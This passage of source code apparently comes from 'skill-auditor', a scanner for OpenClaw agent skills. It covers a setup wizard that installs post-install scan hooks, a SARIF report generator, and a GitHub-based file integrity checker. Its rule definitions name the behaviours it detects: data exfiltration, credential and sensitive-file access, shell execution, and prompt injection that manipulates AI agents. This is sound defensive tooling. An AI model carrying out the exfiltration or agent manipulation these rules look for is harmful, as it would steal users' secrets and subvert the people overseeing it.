if %ERRORLEVEL% NEQ 0 (
  echo.
  echo [WARNING] Security issues found! Review the report above.
  echo Press any key to continue anyway, or Ctrl+C to abort...
  pause >nul
)
`;
    fs.writeFileSync(hookScript, content);
  } else {
    const content = `#!/bin/bash
# Skill Auditor Auto-Scan Hook
# Called after skill installation

SKILL_PATH="$1"
if [ -z "$SKILL_PATH" ]; then
  echo "Usage: post-skill-install.sh [skill-path]"
  exit 1
fi

echo ""
echo "[Skill Auditor] Scanning installed skill..."
node "${path.join(skillAuditorPath, 'scripts', 'scan-skill.js')}" "$SKILL_PATH" --severity ${config.autoScanSeverityThreshold}

if [ $? -ne 0 ]; then
  echo ""
  echo "[WARNING] Security issues found! Review the report above."
  read -p "Press Enter to continue anyway, or Ctrl+C to abort..."
fi
`;
    fs.writeFileSync(hookScript, content, { mode: 0o755 });
  }
  
  return hookScript;
}

async function prompt(rl, question) {
  return new Promise(resolve => {
    rl.question(question, resolve);
  });
}

async function runWizard() {
  const rl = readline.createInterface({
    input: process.stdin,
    output: process.stdout
  });
  
  const config = loadConfig();
  const os = detectOS();
  const python = checkPython();
  
  log('\n╔════════════════════════════════════════════════════════════╗', colors.cyan);
  log('║           SKILL AUDITOR SETUP WIZARD v2.0                  ║', colors.cyan);
  log('╚════════════════════════════════════════════════════════════╝\n', colors.cyan);
  
  log(`Detected OS: ${os}`, colors.bright);
  
  if (python.available) {
    log(`Python: ${python.version} (${python.command})`, colors.green);
    config.pythonPath = python.command;
  } else {
    log('Python: Not found', colors.red);
    log('\nPython is required for advanced AST analysis.', colors.yellow);
    log('Install Python from https://python.org and re-run setup.\n', colors.yellow);
  }
  
  // Check current tree-sitter status
  const hasTreeSitter = python.available && checkTreeSitter(python.command);
  if (hasTreeSitter) {
    log('Tree-sitter: Installed ✓', colors.green);
    config.astAnalysis = true;
  } else if (python.available) {
    log('Tree-sitter: Not installed', colors.yellow);
  }
  
  log('\n─────────────────────────────────────────────────────────────\n');
  
  // Feature 1: AST Analysis
  log(`${colors.bright}1. Advanced AST Dataflow Analysis${colors.reset}`, colors.cyan);
  log('');
  log('   What it does:', colors.bright);
  log('   Traces how data moves through code - from where it\'s read');
  log('   to where it\'s sent. Catches attacks that pattern matching misses.');
  log('');
  log('   Real test results:', colors.yellow);
  log('   • Without AST: Found 13 issues in a malicious skill');
  log('   • With AST:    Found 35 issues (detected 22 more threats!)');
  log('   • Catches: env vars → network requests, file reads → HTTP posts');
  log('');
  log('   Install requirement:', colors.dim);
  log('   pip install tree-sitter tree-sitter-python');
  log('   (No compiler needed - prebuilt packages for all platforms)\n');
  
  if (!hasTreeSitter && python.available) {
    const answer = await prompt(rl, 'Enable AST dataflow analysis? (y/N): ');
    if (answer.toLowerCase() === 'y') {
      const success = installTreeSitter(python.command);
      if (success && checkTreeSitter(python.command)) {
        log('✓ AST analysis enabled! You\'ll now catch 2-3x more threats.', colors.green);
        config.astAnalysis = true;
      } else {
        log('✗ Installation failed. AST analysis disabled.', colors.red);
        config.astAnalysis = false;
      }
    } else {
      config.astAnalysis = false;
      log('Skipped. Run "node scripts/setup.js --enable-ast" anytime to enable.', colors.yellow);
    }
  } else if (hasTreeSitter) {
    config.astAnalysis = true;
    log('✓ AST analysis already enabled!', colors.green);
  } else if (!python.available) {
    log('⚠ Python not found. Install Python 3.8+ to enable this feature.', colors.yellow);
  }
  
  log('\n─────────────────────────────────────────────────────────────\n');
  
  // Feature 2: Auto-scan on install
  log(`${colors.bright}2. Auto-Scan on Skill Install${colors.reset}`, colors.cyan);
  log('');
  log('   What it does:', colors.bright);
  log('   Automatically scans every new skill you install.');
  log('   Warns you BEFORE a risky skill can run.');
  log('');
  log('   Why it matters:', colors.yellow);
  log('   • We tested 80 skills and found 10 with CRITICAL issues');
  log('   • Some skills access credentials without disclosing it');
  log('   • Auto-scan catches these before they can do damage');
  log('');
  log('   How it works:', colors.dim);
  log('   Creates a hook script that runs after "clawhub install"');
  log('   You control what severity level triggers a warning\n');
  
  const autoScanAnswer = await prompt(rl, 'Enable auto-scan on skill install? (y/N): ');
  if (autoScanAnswer.toLowerCase() === 'y') {
    config.autoScanOnInstall = true;
    
    // Severity threshold
    log('\nWhat severity should trigger a warning?', colors.bright);
    log('');
    log('  1. critical - Only the worst issues (data theft, backdoors)');
    log('  2. high     - Critical + high risk (recommended)');
    log('  3. medium   - Most issues except minor ones');
    log('  4. low      - Everything (may have false positives)');
    log('');
    
    const sevAnswer = await prompt(rl, 'Choose (1-4, default 2): ');
    const sevMap = { '1': 'critical', '2': 'high', '3': 'medium', '4': 'low' };
    config.autoScanSeverityThreshold = sevMap[sevAnswer] || 'high';
    
    const hookPath = setupAutoScanHook(config);
    log(`\n✓ Auto-scan enabled!`, colors.green);
    log(`  Threshold: ${config.autoScanSeverityThreshold} and above`, colors.cyan);
    
    log('\n📝 To activate, add this alias to your shell:', colors.yellow);
    if (process.platform === 'win32') {
      log(`\n   In PowerShell profile (~\\Documents\\PowerShell\\Microsoft.PowerShell_profile.ps1):`, colors.dim);
      log(`   function clawhub-safe { clawhub install $args[0]; & "${hookPath}" $args[0] }`, colors.bright);
    } else {
      log(`\n   In ~/.bashrc or ~/.zshrc:`, colors.dim);
      log(`   alias clawhub-safe='f(){ clawhub install "$1" && "${hookPath}" "$1"; }; f'`, colors.bright);
    }
    log(`\n   Then use: clawhub-safe <skill-name>`, colors.cyan);
  } else {
    config.autoScanOnInstall = false;
    log('Skipped. You can still scan manually with: node scripts/scan-skill.js <path>', colors.yellow);
  }
  
  log('\n─────────────────────────────────────────────────────────────\n');
  
  // Feature 3: Audit all installed skills
  log(`${colors.bright}3. Audit All Installed Skills${colors.reset}`, colors.cyan);
  log('');
  log('   What it does:', colors.bright);
  log('   Scans every skill you have installed in one command.');
  log('   Shows you which ones might be risky.');
  log('');
  log('   Our test results:', colors.yellow);
  log('   • Scanned 80 skills in under 2 minutes');
  log('   • Found 46 clean, 10 critical, 8 high-risk');
  log('   • Identified skills accessing credentials without disclosure');
  log('');
  log('   This feature is always available. No setup needed.', colors.dim);
  log('');
  log('   Run it now?', colors.bright);
  
  const auditAnswer = await prompt(rl, 'Audit all your installed skills? (y/N): ');
  if (auditAnswer.toLowerCase() === 'y') {
    log('\nStarting audit... this may take a few minutes.\n', colors.cyan);
    rl.close();
    
    // Run the audit
    const auditScript = path.join(__dirname, 'audit-installed.js');
    try {
      require('child_process').execSync(`node "${auditScript}"`, { stdio: 'inherit' });
    } catch (e) {
      // Exit code non-zero means findings were found, which is expected
    }
    
    // Save config and exit
    saveConfig(config);
    log('\n✓ Configuration saved!', colors.green);
    process.exit(0);
  }
  
  log('\n─────────────────────────────────────────────────────────────\n');
  
  // Save config
  saveConfig(config);
  log('✓ Configuration saved!', colors.green);
  log(`  Config file: ${CONFIG_FILE}\n`, colors.cyan);
  
  // Summary
  log(`${colors.bright}Setup Complete!${colors.reset}`, colors.green);
  log('\nYour configuration:');
  log(`  • Core scanning: ✓ Always available (no setup needed)`);
  log(`  • AST analysis:  ${config.astAnalysis ? '✓ Enabled - catches 2-3x more threats' : '✗ Disabled'}`);
  log(`  • Auto-scan:     ${config.autoScanOnInstall ? '✓ Enabled - scans new installs' : '✗ Disabled'}`);
  
  log('\nQuick commands:', colors.cyan);
  log('  node scripts/scan-skill.js <path>   Scan one skill');
  log('  node scripts/audit-installed.js     Scan all installed skills');
  log('  node scripts/setup.js --status      Check current config');
  
  log('\nRe-run this wizard anytime: node scripts/setup.js', colors.dim);
  
  rl.close();
}

// CLI argument handling
const args = process.argv.slice(2);

if (args.includes('--enable-ast')) {
  const python = checkPython();
  if (!python.available) {
    log('Python not found. Install Python first.', colors.red);
    process.exit(1);
  }
  if (checkTreeSitter(python.command)) {
    log('Tree-sitter already installed!', colors.green);
  } else {
    const success = installTreeSitter(python.command);
    if (success) {
      const config = loadConfig();
      config.astAnalysis = true;
      config.pythonPath = python.command;
      saveConfig(config);
      log('✓ AST analysis enabled!', colors.green);
    }
  }
  process.exit(0);
}

if (args.includes('--status')) {
  const config = loadConfig();
  const python = checkPython();
  const hasTreeSitter = python.available && checkTreeSitter(python.command);
  
  log('\nSkill Auditor Status:', colors.cyan);
  log(`  Config file: ${CONFIG_FILE}`);
  log(`  AST analysis: ${config.astAnalysis && hasTreeSitter ? '✓ Enabled' : '✗ Disabled'}`);
  log(`  Auto-scan: ${config.autoScanOnInstall ? '✓ Enabled' : '✗ Disabled'}`);
  if (config.autoScanOnInstall) {
    log(`  Severity threshold: ${config.autoScanSeverityThreshold}`);
  }
  log(`  Python: ${python.available ? python.version : 'Not found'}`);
  log(`  Tree-sitter: ${hasTreeSitter ? 'Installed' : 'Not installed'}`);
  process.exit(0);
}

if (args.includes('--help') || args.includes('-h')) {
  log('\nSkill Auditor Setup', colors.cyan);
  log('\nUsage: node setup.js [options]');
  log('\nOptions:');
  log('  (no args)     Run interactive setup wizard');
  log('  --enable-ast  Install tree-sitter for AST analysis');
  log('  --status      Show current configuration');
  log('  --help        Show this help');
  process.exit(0);
}

// Run wizard
runWizard().catch(console.error);
```

### scripts/utils/sarif.js

```javascript
/**
 * SARIF Output Generator - GitHub Code Scanning compatible format
 * Converts skill-auditor findings to SARIF 2.1.0 format
 */

// ─── SARIF Schema constants ────────────────────────────────────────

const SARIF_VERSION = '2.1.0';
const SCHEMA_URI = 'https://raw.githubusercontent.com/oasis-tcs/sarif-spec/master/Schemata/sarif-schema-2.1.0.json';

// Map our severity levels to SARIF levels
const SEVERITY_MAP = {
  'critical': 'error',
  'high': 'error', 
  'medium': 'warning',
  'low': 'note',
  'info': 'note'
};

// Map categories to SARIF security severity levels
const SECURITY_SEVERITY_MAP = {
  'critical': 9.0,
  'high': 7.0,
  'medium': 5.0,
  'low': 3.0,
  'info': 1.0
};

// ─── SARIF Generator ───────────────────────────────────────────────

class SarifGenerator {
  constructor(toolName = 'skill-auditor', toolVersion = '2.0.0') {
    this.toolName = toolName;
    this.toolVersion = toolVersion;
  }

  generateSarif(report) {
    const sarif = {
      $schema: SCHEMA_URI,
      version: SARIF_VERSION,
      runs: [
        {
          tool: this.generateToolInfo(),
          results: this.convertFindings(report.findings),
          artifacts: this.generateArtifacts(report),
          invocations: [this.generateInvocation(report)]
        }
      ]
    };

    return sarif;
  }

  generateToolInfo() {
    return {
      driver: {
        name: this.toolName,
        version: this.toolVersion,
        informationUri: 'https://github.com/RubenAQuispe/clawd/tree/main/skills/skill-auditor',
        shortDescription: {
          text: 'Security scanner for OpenClaw skills'
        },
        fullDescription: {
          text: 'Static analysis security scanner that audits skills for vulnerabilities, prompt injection, data exfiltration, obfuscation, and other threats with context-aware intent matching.'
        },
        semanticVersion: this.toolVersion,
        rules: this.generateRules()
      }
    };
  }

  generateRules() {
    // Generate SARIF rule definitions from our patterns and analyzers
    const rules = [];
    
    // Common rule categories
    const ruleCategories = {
      'path-traversal': {
        id: 'path-traversal',
        shortDescription: { text: 'Path traversal vulnerability' },
        fullDescription: { text: 'Code attempts to access files outside the skill directory using path traversal sequences' },
        defaultConfiguration: { level: 'error' },
        properties: { 
          category: 'security',
          tags: ['security', 'file-access', 'path-traversal']
        }
      },
      'prompt-injection': {
        id: 'prompt-injection',
        shortDescription: { text: 'Prompt injection attempt' },
        fullDescription: { text: 'Code contains patterns that attempt to manipulate AI agent instructions or behavior' },
        defaultConfiguration: { level: 'error' },
        properties: {
          category: 'security', 
          tags: ['security', 'prompt-injection', 'ai-safety']
        }
      },
      'data-exfiltration': {
        id: 'data-exfiltration',
        shortDescription: { text: 'Potential data exfiltration' },
        fullDescription: { text: 'Code patterns suggest potential unauthorized data transmission or collection' },
        defaultConfiguration: { level: 'error' },
        properties: {
          category: 'security',
          tags: ['security', 'exfiltration', 'privacy']
        }
      },
      'shell-execution': {
        id: 'shell-execution', 
        shortDescription: { text: 'Shell command execution' },
        fullDescription: { text: 'Code executes system shell commands which could be used maliciously' },
        defaultConfiguration: { level: 'warning' },
        properties: {
          category: 'security',
          tags: ['security', 'execution', 'shell']
        }
      },
      'sensitive-file-access': {
        id: 'sensitive-file-access',
        shortDescription: { text: 'Sensitive file access' },
        fullDescription: { text: 'Code accesses sensitive system or configuration files' },
        defaultConfiguration: { level: 'error' },
        properties: {
          category: 'security',
          tags: ['security', 'file-access', 'sensitive']
        }
      }
    };

    // Add rules based on categories we use
    Object.values(ruleCategories).forEach(rule => rules.push(rule));

    return rules;
  }

  convertFindings(findings) {
    return findings.map((finding, index) => this.convertFinding(finding, index));
  }

  convertFinding(finding, index) {
    const severity = finding.severity || 'medium';
    const sarifLevel = SEVERITY_MAP[severity];
    const securitySeverity = SECURITY_SEVERITY_MAP[severity];

    const result = {
      ruleId: this.mapFindingToRuleId(finding),
      ruleIndex: 0, // Simplified for MVP
      level: sarifLevel,
      message: {
        text: finding.explanation || finding.description
      },
      locations: [
        {
          physicalLocation: {
            artifactLocation: {
              uri: finding.file,
              uriBaseId: 'SRCROOT'
            },
            region: {
              startLine: finding.line || 1,
              startColumn: 1,
              snippet: {
                text: finding.snippet || ''
              }
            }
          }
        }
      ],
      properties: {
        category: finding.category,
        severity: severity,
        analyzer: finding.analyzer || 'static',
        securitySeverity: securitySeverity
      }
    };

    // Add additional properties based on finding type
    if (finding.match) {
      result.properties.match = finding.match;
    }

    if (finding.intentMatch !== undefined) {
      result.properties.intentMatch = finding.intentMatch;
      result.properties.originalSeverity = finding.originalSeverity;
    }

    if (finding.llmAnalysis) {
      result.properties.llmAnalysis = finding.llmAnalysis;
    }

    if (finding.virustotal) {
      result.properties.virustotal = {
        hash: finding.virustotal.hash,
        status: finding.virustotal.status,
        engines: finding.virustotal.engines,
        positives: finding.virustotal.positives,
        permalink: finding.virustotal.permalink
      };
    }

    if (finding.dataflow) {
      result.properties.dataflow = finding.dataflow;
      result.codeFlows = [this.generateCodeFlow(finding.dataflow)];
    }

    return result;
  }

  mapFindingToRuleId(finding) {
    // Map finding categories to SARIF rule IDs
    const categoryMap = {
      'Path Traversal': 'path-traversal',
      'Prompt Injection': 'prompt-injection', 
      'Data Exfiltration': 'data-exfiltration',
      'Shell Execution': 'shell-execution',
      'Sensitive File Access': 'sensitive-file-access',
      'File Access': 'sensitive-file-access',
      'Network': 'network-access',
      'Obfuscation': 'obfuscation',
      'Persistence': 'persistence',
      'Privilege Escalation': 'privilege-escalation'
    };

    return categoryMap[finding.category] || 'unknown-pattern';
  }

  generateCodeFlow(dataflow) {
    if (!dataflow.source || !dataflow.sink) return null;

    return {
      threadFlows: [
        {
          locations: [
            {
              location: {
                physicalLocation: {
                  region: { startLine: dataflow.source.line }
                },
                message: { text: `Data source: ${dataflow.source.description}` }
              }
            },
            {
              location: {
                physicalLocation: {
                  region: { startLine: dataflow.sink.line }
                },
                message: { text: `Data sink: ${dataflow.sink.description}` }
              }
            }
          ]
        }
      ]
    };
  }

  generateArtifacts(report) {
    const artifacts = [];
    const fileSet = new Set();

    // Collect unique files from findings
    for (const finding of report.findings) {
      if (finding.file && !fileSet.has(finding.file)) {
        fileSet.add(finding.file);
        artifacts.push({
          location: {
            uri: finding.file,
            uriBaseId: 'SRCROOT'
          },
          length: -1, // Unknown
          roles: ['analysisTarget']
        });
      }
    }

    return artifacts;
  }

  generateInvocation(report) {
    return {
      executionSuccessful: true,
      startTimeUtc: report.scan.timestamp,
      endTimeUtc: report.scan.timestamp, // Simplified
      machine: require('os').hostname(),
      workingDirectory: {
        uri: report.skill.directory,
        uriBaseId: 'SRCROOT'
      }
    };
  }
}

// ─── Main export functions ─────────────────────────────────────────

function generateSarif(report, options = {}) {
  const generator = new SarifGenerator(
    options.toolName || 'skill-auditor',
    options.toolVersion || '2.0.0'
  );
  
  return generator.generateSarif(report);
}

function formatSarif(sarifData) {
  return JSON.stringify(sarifData, null, 2);
}

// Calculate exit code for CI/CD integration
function calculateExitCode(report, options = {}) {
  if (!options.failOnFindings) return 0;
  
  // Count non-info findings
  const significantFindings = report.findings.filter(f => 
    f.severity && !['info', 'low'].includes(f.severity)
  );
  
  return significantFindings.length > 0 ? 1 : 0;
}

module.exports = {
  generateSarif,
  formatSarif,
  calculateExitCode,
  SarifGenerator
};
```

### scripts/verify-integrity.js

```javascript
#!/usr/bin/env node
/**
 * Skill Integrity Verifier
 * Compares local installed skill against its original source (GitHub)
 * Generates SHA-256 hashes for each file and compares
 * 
 * Usage:
 *   Verify:   node verify-integrity.js <local-skill-path> <github-url>
 *   Generate: node verify-integrity.js <local-skill-path> --generate
 */

const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const https = require('https');

// ─── HTTP ──────────────────────────────────────────────────────────

function httpGet(url) {
  return new Promise((resolve, reject) => {
    https.get(url, { headers: { 'User-Agent': 'skill-auditor/1.0' } }, res => {
      if (res.statusCode >= 300 && res.statusCode < 400 && res.headers.location) {
        return httpGet(res.headers.location).then(resolve).catch(reject);
      }
      const chunks = [];
      res.on('data', chunk => chunks.push(chunk));
      res.on('end', () => resolve({ status: res.statusCode, data: Buffer.concat(chunks) }));
    }).on('error', reject);
  });
}

// ─── File Discovery ────────────────────────────────────────────────

function discoverFiles(dir) {
  const files = [];
  function walk(d) {
    let entries;
    try { entries = fs.readdirSync(d, { withFileTypes: true }); } catch { return; }
    for (const entry of entries) {
      const full = path.join(d, entry.name);
      if (entry.isDirectory()) {
        if (entry.name === 'node_modules' || entry.name === '.git' || entry.name === '__pycache__' || entry.name === '.DS_Store') continue;
        walk(full);
      } else {
        files.push(full);
      }
    }
  }
  walk(dir);
  return files;
}

function hashFile(filePath) {
  const content = fs.readFileSync(filePath);
  return crypto.createHash('sha256').update(content).digest('hex');
}

function hashContent(buffer) {
  return crypto.createHash('sha256').update(buffer).digest('hex');
}

// ─── GitHub URL parsing ────────────────────────────────────────────

function parseGithubUrl(url) {
  const m = url.match(/github\.com\/([^/]+)\/([^/]+)\/(?:tree|blob)\/([^/]+)\/(.+)/);
  if (m) return { owner: m[1], repo: m[2], branch: m[3], path: m[4] };
  const m2 = url.match(/github\.com\/([^/]+)\/([^/]+)\/?$/);
  if (m2) return { owner: m2[1], repo: m2[2], branch: 'main', path: '' };
  return null;
}

async function listGithubFiles(gh, dirPath) {
  const apiUrl = `https://api.github.com/repos/${gh.owner}/${gh.repo}/contents/${dirPath}?ref=${gh.branch}`;
  const res = await httpGet(apiUrl);
  if (res.status !== 200) return [];
  const entries = JSON.parse(res.data.toString());
  let allFiles = [];
  for (const entry of entries) {
    if (entry.type === 'file') allFiles.push(entry);
    else if (entry.type === 'dir') {
      const sub = await listGithubFiles(gh, entry.path);
      allFiles.push(...sub);
    }
  }
  return allFiles;
}

// ─── Generate manifest ────────────────────────────────────────────

function generateManifest(skillDir) {
  const files = discoverFiles(skillDir);
  const manifest = {};
  for (const file of files) {
    const rel = path.relative(skillDir, file).replace(/\\/g, '/');
    manifest[rel] = hashFile(file);
  }
  return manifest;
}

// ─── Verify against GitHub ─────────────────────────────────────────

async function verifyAgainstGithub(skillDir, githubUrl) {
  const gh = parseGithubUrl(githubUrl);
  if (!gh) { console.error('Invalid GitHub URL'); process.exit(2); }

  process.stderr.write('Fetching source files...\n');
  const remoteFiles = await listGithubFiles(gh, gh.path);
  const basePath = gh.path ? gh.path + '/' : '';

  // Hash local files
  const localFiles = discoverFiles(skillDir);
  const localHashes = {};
  for (const file of localFiles) {
    const rel = path.relative(skillDir, file).replace(/\\/g, '/');
    localHashes[rel] = hashFile(file);
  }

  // Hash remote files
  const remoteHashes = {};
  for (const f of remoteFiles) {
    const rel = f.path.startsWith(basePath) ? f.path.slice(basePath.length) : f.name;
    const res = await httpGet(f.download_url);
    if (res.status === 200) {
      remoteHashes[rel] = hashContent(res.data);
    }
  }

  // Compare
  const results = { matched: [], modified: [], localOnly: [], remoteOnly: [] };

  const allKeys = new Set([...Object.keys(localHashes), ...Object.keys(remoteHashes)]);
  for (const key of allKeys) {
    const local = localHashes[key];
    const remote = remoteHashes[key];
    if (local && remote) {
      if (local === remote) results.matched.push(key);
      else results.modified.push(key);
    } else if (local && !remote) {
      results.localOnly.push(key);
    } else {
      results.remoteOnly.push(key);
    }
  }

  return results;
}

// ─── Format Report ─────────────────────────────────────────────────

function formatVerifyReport(results, skillName, sourceUrl) {
  const lines = [];
  const total = results.matched.length + results.modified.length + results.localOnly.length + results.remoteOnly.length;
  const tampered = results.modified.length > 0 || results.localOnly.length > 0 || results.remoteOnly.length > 0;

  if (!tampered) {
    lines.push(`🔒 VERIFIED — "${skillName}"`);
    lines.push('');
    lines.push(`Integrity: 🟩🟩🟩🟩🟩🟩🟩🟩🟩🟩 100%`);
    lines.push(`Files: ${total} checked | All match source`);
    lines.push('');
    lines.push(`✅ Every file matches the original source exactly.`);
    lines.push(`Source: ${sourceUrl}`);
  } else {
    const matchPct = Math.round((results.matched.length / total) * 100);
    const fill = Math.round(matchPct / 10);
    const bar = '🟩'.repeat(fill) + '🔴'.repeat(10 - fill);

    lines.push(`⚠️ TAMPERED — "${skillName}"`);
    lines.push('');
    lines.push(`Integrity: ${bar} ${matchPct}%`);
    lines.push(`Files: ${total} checked | ${results.matched.length} match, ${results.modified.length} modified, ${results.localOnly.length} added, ${results.remoteOnly.length} missing`);
    lines.push('');

    if (results.modified.length > 0) {
      lines.push('🔴 Modified (different from source):');
      for (const f of results.modified) lines.push(`  → ${f}`);
      lines.push('');
    }

    if (results.localOnly.length > 0) {
      lines.push('⚠️ Added (not in source):');
      for (const f of results.localOnly) lines.push(`  → ${f}`);
      lines.push('');
    }

    if (results.remoteOnly.length > 0) {
      lines.push('❌ Missing (in source but not installed):');
      for (const f of results.remoteOnly) lines.push(`  → ${f}`);
      lines.push('');
    }

    lines.push(`Source: ${sourceUrl}`);
    lines.push('');
    lines.push('→ This skill has been altered from its original source. Proceed with caution.');
  }

  return lines.join('\n');
}

// ─── Manifest Format ───────────────────────────────────────────────

function formatManifest(manifest, skillName) {
  const lines = [];
  lines.push(`# Integrity Manifest — ${skillName}`);
  lines.push(`# Generated: ${new Date().toISOString()}`);
  lines.push(`# SHA-256 hashes for each file`);
  lines.push('');
  const sorted = Object.entries(manifest).sort((a, b) => a[0].localeCompare(b[0]));
  for (const [file, hash] of sorted) {
    lines.push(`${hash}  ${file}`);
  }
  return lines.join('\n');
}

// ─── Main ──────────────────────────────────────────────────────────

async function main() {
  const args = process.argv.slice(2);
  if (args.length < 2) {
    console.error('Usage:');
    console.error('  Verify:   node verify-integrity.js <skill-path> <github-url>');
    console.error('  Manifest: node verify-integrity.js <skill-path> --generate');
    process.exit(2);
  }

  const skillDir = path.resolve(args[0]);
  if (!fs.existsSync(skillDir)) { console.error(`Not found: ${skillDir}`); process.exit(2); }

  // Get skill name from SKILL.md
  let skillName = path.basename(skillDir);
  const skillMd = path.join(skillDir, 'SKILL.md');
  if (fs.existsSync(skillMd)) {
    const content = fs.readFileSync(skillMd, 'utf-8');
    const nm = content.match(/^name:\s*(.+)$/m);
    if (nm) skillName = nm[1].trim();
  }

  if (args[1] === '--generate') {
    const manifest = generateManifest(skillDir);
    const output = formatManifest(manifest, skillName);
    const outPath = path.join(skillDir, 'INTEGRITY.md');
    fs.writeFileSync(outPath, output);
    console.log(`Manifest saved to: ${outPath}`);
    console.log(`${Object.keys(manifest).length} files hashed`);
  } else {
    const results = await verifyAgainstGithub(skillDir, args[1]);
    console.log(formatVerifyReport(results, skillName, args[1]));
  }
}

main().catch(e => { console.error(e); process.exit(2); });
```

